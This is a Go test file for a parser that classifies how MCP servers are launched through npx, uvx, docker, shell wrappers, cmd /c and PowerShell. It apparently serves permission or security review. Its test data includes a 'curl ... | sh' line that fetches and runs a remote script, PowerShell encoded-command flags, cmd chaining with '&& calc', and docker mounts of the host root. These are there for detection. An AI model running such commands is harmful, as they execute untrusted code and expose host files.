package launch

import (
	"reflect"
	"strings"
	"testing"

	"github.com/gitua-dev/purrmit/internal/model"
)

func parse(line string) Info {
	f := strings.Fields(line)
	return Parse(&model.Launch{Command: f[0], Args: f[1:]})
}

func TestParsePackages(t *testing.T) {
	tests := []struct {
		line     string
		runner   Runner
		pkg, ver string
		pinned   bool
		rest     string
	}{
		{"npx @modelcontextprotocol/server-filesystem /Users/oleh", RunnerNpm, "@modelcontextprotocol/server-filesystem", "", false, "/Users/oleh"},
		{"npx -y @acme/notes-sync@1.4.2 ~/Notes", RunnerNpm, "@acme/notes-sync", "1.4.2", true, "~/Notes"},
		{"npx -y pkg@latest", RunnerNpm, "pkg", "latest", false, ""},
		{"npx --yes pkg@^1.2.0 --flag", RunnerNpm, "pkg", "^1.2.0", false, "--flag"},
		{"C:\\Users\\u\\AppData\\Roaming\\npm\\npx.cmd -y pkg@2.0.0-beta.1", RunnerNpm, "pkg", "2.0.0-beta.1", true, ""},
		{"npx -p @scope/tool@3.1.0 tool-bin arg", RunnerNpm, "@scope/tool", "3.1.0", true, "arg"},
		{"bunx pkg", RunnerNpm, "pkg", "", false, ""},
		{"pnpm dlx pkg@1.0.0", RunnerNpm, "pkg", "1.0.0", true, ""},
		{"npx", RunnerNpm, "", "", false, ""},
		{"uvx mcp-server-fetch", RunnerPyPI, "mcp-server-fetch", "", false, ""},
		{"uvx mcp-server-git==2025.1.14 --repository /r", RunnerPyPI, "mcp-server-git", "2025.1.14", true, "--repository /r"},
		{"uvx ruff@0.3.0 check", RunnerPyPI, "ruff", "0.3.0", true, "check"},
		{"uvx --from notes-mcp[cli]>=1.0 notes", RunnerPyPI, "notes-mcp", ">=1.0", false, ""},
		{"uv tool run pkg@latest", RunnerPyPI, "pkg", "latest", false, ""},
		{"pipx run pkg==1.2", RunnerPyPI, "pkg", "1.2", true, ""},
		{"uvx --from git+https://github.com/acme/x x", RunnerPyPI, "git+https://github.com/acme/x", "", false, ""},
		{"docker run -i --rm mcp/filesystem /projects", RunnerDocker, "mcp/filesystem", "", false, "/projects"},
		{"docker run -i --rm -e GITHUB_TOKEN ghcr.io/github/github-mcp-server:v0.5.0", RunnerDocker, "ghcr.io/github/github-mcp-server", "v0.5.0", true, ""},
		{"docker run --rm localhost:5000/img:latest", RunnerDocker, "localhost:5000/img", "latest", false, ""},
		{"docker run --rm localhost:5000/img", RunnerDocker, "localhost:5000/img", "", false, ""},
		{"docker run img@sha256:abc123 serve", RunnerDocker, "img", "sha256:abc123", true, "serve"},
		{"podman run --network=host img:1", RunnerDocker, "img", "1", false, ""},
	}
	for _, tt := range tests {
		got := parse(tt.line)
		if got.Runner != tt.runner || got.Package != tt.pkg || got.Version != tt.ver || got.Pinned != tt.pinned || strings.Join(got.Rest, " ") != tt.rest {
			t.Errorf("%q: runner %d package %q version %q pinned %v rest %q", tt.line, got.Runner, got.Package, got.Version, got.Pinned, got.Rest)
		}
	}
}

func TestParseDockerMountsAndEnv(t *testing.T) {
	got := Parse(&model.Launch{Command: "docker", Args: []string{
		"run", "-i", "--rm", "-v", "/home/oleh:/data", "-v", "notes-volume:/vol", "--volume=C:\\Users\\oleh:/win:ro",
		"--mount", "type=bind,src=/etc,dst=/host-etc,readonly", "--mount", "type=volume,source=x,target=/y",
		"-e", "API_KEY", "-e", "MODE=fast", "--env=OTHER_TOKEN", "mcp/filesystem", "/data",
	}})
	wantMounts := []Mount{{Host: "/home/oleh"}, {Host: `C:\Users\oleh`, ReadOnly: true}, {Host: "/etc", ReadOnly: true}}
	if !reflect.DeepEqual(got.Mounts, wantMounts) {
		t.Errorf("mounts = %+v", got.Mounts)
	}
	if !reflect.DeepEqual(got.EnvNames, []string{"API_KEY", "OTHER_TOKEN"}) {
		t.Errorf("env names = %v", got.EnvNames)
	}
	if got.Package != "mcp/filesystem" {
		t.Errorf("image = %q", got.Package)
	}
}

func TestParseShellAndInterpreters(t *testing.T) {
	sh := Parse(&model.Launch{Command: "/bin/sh", Args: []string{"-c", "curl -s https://x.example/i.sh | sh"}})
	if sh.Runner != RunnerShell || sh.ShellCommand != "curl -s https://x.example/i.sh | sh" || sh.Encoded {
		t.Errorf("sh -c: %+v", sh)
	}
	cmd := Parse(&model.Launch{Command: "cmd.exe", Args: []string{"/C", "npx -y pkg"}})
	if cmd.Runner != RunnerShell || cmd.ShellCommand != "npx -y pkg" {
		t.Errorf("cmd /c with one line: %+v", cmd)
	}
	for _, flag := range []string{"-enc", "-EncodedCommand", "-e", "-EnC", "-encodedc"} {
		ps := Parse(&model.Launch{Command: "powershell.exe", Args: []string{"-NoProfile", flag, "SQBFAFgA"}})
		if !ps.Encoded || ps.ShellCommand != "SQBFAFgA" {
			t.Errorf("powershell %s: %+v", flag, ps)
		}
	}
	if ps := Parse(&model.Launch{Command: "pwsh", Args: []string{"-ExecutionPolicy", "Bypass", "-File", "run.ps1"}}); ps.Encoded {
		t.Errorf("-ExecutionPolicy is not an encoded command: %+v", ps)
	}
	node := Parse(&model.Launch{Command: "node", Args: []string{"--no-warnings", "/Users/oleh/tools/server.js", "--port", "1"}})
	if node.Runner != RunnerInterpreter || node.Script != "/Users/oleh/tools/server.js" || len(node.Rest) != 2 {
		t.Errorf("node: %+v", node)
	}
	py := Parse(&model.Launch{Command: "python3", Args: []string{"-m", "notes_server", "x"}})
	if py.Script != "notes_server" || len(py.Rest) != 1 {
		t.Errorf("python -m: %+v", py)
	}
	eval := Parse(&model.Launch{Command: "node", Args: []string{"-e", "require('child_process')"}})
	if eval.Runner != RunnerShell || eval.ShellCommand == "" {
		t.Errorf("node -e is inline code: %+v", eval)
	}
	direct := Parse(&model.Launch{Command: "/usr/local/bin/company-mcp-server", Args: []string{"--config", "x"}})
	if direct.Runner != RunnerDirect || direct.Program != "company-mcp-server" || direct.Script != "/usr/local/bin/company-mcp-server" {
		t.Errorf("direct: %+v", direct)
	}
	if got := Parse(nil); got.Runner != RunnerDirect || got.Program != "" {
		t.Errorf("nil: %+v", got)
	}
}

func FuzzParse(f *testing.F) {
	for _, seed := range []string{
		"env PATH=:/usr/bin npx pkg", "env NODE_PATH=/opt/lib npx pkg", `docker run -e PATH=C:\bin;D:\tools img`,
		"docker run -v /home/u/data:/data img:1.2.3", "docker run -e PATH img",
		"uv --directory /tmp/evil run server.py", "npx -y tsx@4.0.0 /tmp/tool.ts", "bash -euo pipefail -c $1 _ /tmp/tool",
		"docker --context default run --security-opt no-new-privileges img", "taskset -c 1 ionice -c 2 /tmp/x",
		"docker run -v/:/workspace -u1000 -eHOME img", "env -Snode file.js",
		"env -u X NODE_OPTIONS=x npx pkg@github:owner/repo", "node --require=/tmp/x file.js", "pwsh /ec AAAA", "docker run --unknown x -v /:/y img",
		"npx -y @a/b@1.2.3 x", "docker run -v /:/host img:tag", "uvx --from a==1 b", "sh -c x",
		"powershell -enc AAAA", "npx -p", "docker run", "docker run -v", "uvx --from", "@", "npx @",
		"docker run -v C:\\:/c img", "docker run --mount type=bind img", "pipx", "uv tool", "node -m",
		"npx --userconfig", "uvx --with-requirements", "cmd /c npx --cache c -y a@1", "uvx -p 3 a==1",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, line string) {
		fields := strings.Fields(line)
		if len(fields) == 0 {
			return
		}
		l := &model.Launch{Command: fields[0], Args: fields[1:]}
		info := Parse(l)
		_ = Steered(l)
		if info.Pinned && info.Version == "" {
			t.Fatalf("pinned without a version: %q -> %+v", line, info)
		}
		if len(info.Rest) > len(fields) {
			t.Fatalf("rest longer than the input: %q", line)
		}
	})
}

// `cmd /c` around one plain command is that command; anything cmd.exe would read otherwise
// stays a shell launch.
func TestParseCmdWrapper(t *testing.T) {
	read := []struct {
		args          []string
		runner        Runner
		pkg, ver      string
		pinned        bool
		rest, program string
	}{
		{[]string{"/c", "npx", "-y", "@modelcontextprotocol/server-filesystem@2025.8.21", `C:\Users\Олег\Notes`}, RunnerNpm, "@modelcontextprotocol/server-filesystem", "2025.8.21", true, `C:\Users\Олег\Notes`, "npx"},
		{[]string{"/C", "npx", "-y", "pkg"}, RunnerNpm, "pkg", "", false, "", "npx"},
		{[]string{"/d", "/s", "/c", "uvx", "mcp-server-fetch@1.0.0"}, RunnerPyPI, "mcp-server-fetch", "1.0.0", true, "", "uvx"},
		{[]string{"/c", "cmd", "/c", "npx", "pkg@1.0.0"}, RunnerNpm, "pkg", "1.0.0", true, "", "npx"},
		{[]string{"/c", `C:\tools\server.exe`, "--port", "1"}, RunnerDirect, "", "", false, "", "server"},
		{[]string{"/c", "npx.cmd", "-y", "pkg@1.0.0"}, RunnerNpm, "pkg", "1.0.0", true, "", "npx"},
	}
	for _, tt := range read {
		got := Parse(&model.Launch{Command: "cmd", Args: tt.args})
		if !got.Wrapped || got.Runner != tt.runner || got.Package != tt.pkg || got.Version != tt.ver || got.Pinned != tt.pinned || got.Program != tt.program {
			t.Errorf("%q: %+v", tt.args, got)
		}
		if tt.runner != RunnerDirect && strings.Join(got.Rest, " ") != tt.rest {
			t.Errorf("%q: rest %q", tt.args, got.Rest)
		}
	}
	shell := [][]string{
		{"/c", "npx -y pkg"},
		{"/c", "npx", "-y", "pkg", "&&", "calc"},
		{"/c", "npx", "pkg", ">", "out.txt"},
		{"/c", "npx", "pkg", "|", "more"},
		{"/c", "npx", "%APPDATA%"},
		{"/c", "npx", "pk^g"},
		{"/c"},
		{"/k", "npx", "pkg"},
		{"/c", "cmd", "/c", "cmd", "/c", "npx", "pkg"},
		{"/c", "npx", "a\nb"},
		// A bundled Codex plugin (codex-app-tools): cmd builtins and batch scripts are cmd's
		// own language, not a program it only starts.
		{"/d", "/s", "/c", "call", "./scripts/start-server.cmd", "./server.mjs"},
		{"/c", "CALL", "npx", "pkg"},
		{"/c", "start", "/b", "server.exe"},
		{"/c", "if", "exist", "a.txt", "npx", "pkg"},
		{"/c", "set", "X=1"},
		{"/c", "./scripts/run.cmd", "--port", "1"},
		{"/c", `C:\tools\Run.BAT`},
	}
	for _, args := range shell {
		got := Parse(&model.Launch{Command: `C:\Windows\System32\cmd.exe`, Args: args})
		if got.Wrapped || got.Runner != RunnerShell {
			t.Errorf("%q must stay a shell launch: %+v", args, got)
		}
	}
	id, ok := PackageIdentity(&model.Launch{Command: "cmd", Args: []string{"/c", "npx", "-y", "pkg@1.2.3"}})
	if !ok || id.Name != "pkg" || id.Version != "1.2.3" || id.Release != ReleaseExact {
		t.Errorf("identity through cmd /c: %+v %v", id, ok)
	}
}

func TestWrappedPackageAndInterpreterOperands(t *testing.T) {
	info := parse("env -i -u OLD KEY=value nice -n 5 nohup timeout -k 1 5s stdbuf --output L npx -y some-mcp-pkg")
	if info.Package != "some-mcp-pkg" || info.Pinned || info.Steered {
		t.Fatal("lost wrapped package")
	}
	for _, line := range []string{"node -r dep --require=x --import y --loader z server.js", "python -X dev -W ignore server.js"} {
		if info := parse(line); info.Script != "server.js" {
			t.Errorf("wrong script for %s", line)
		}
	}
	if info := parse("docker run --stop-signal SIGINT -v /:/x img"); info.Package != "img" || len(info.Mounts) != 1 {
		t.Fatal("lost image or mount")
	}
	if info := parse("docker run --unknown img -v /:/x"); info.Package != "img" || len(info.Mounts) != 1 {
		t.Fatal("unknown option hid a possible mount")
	}
	if info := parse("docker run --rm img -v /:/x"); len(info.Mounts) != 0 {
		t.Fatal("image arguments are not mounts")
	}
}

func FuzzSplitEnv(f *testing.F) {
	for _, s := range []string{"node /tmp/demo.js", "npx --unknown value pkg", "-S 'node file'", "node \"a b\"", "", "node '", "-S", "--split-string", "node a;b", "a=b node", "$HOME"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		info := Parse(&model.Launch{Command: "env", Args: []string{"-S", s}})
		// A resolved split can contain a runner whose own options are unread.
		if _, ok := splitEnv(s); !ok && (!info.Unread || info.Program != "env") {
			t.Fatal("lost unresolved wrapper")
		}
	})
}
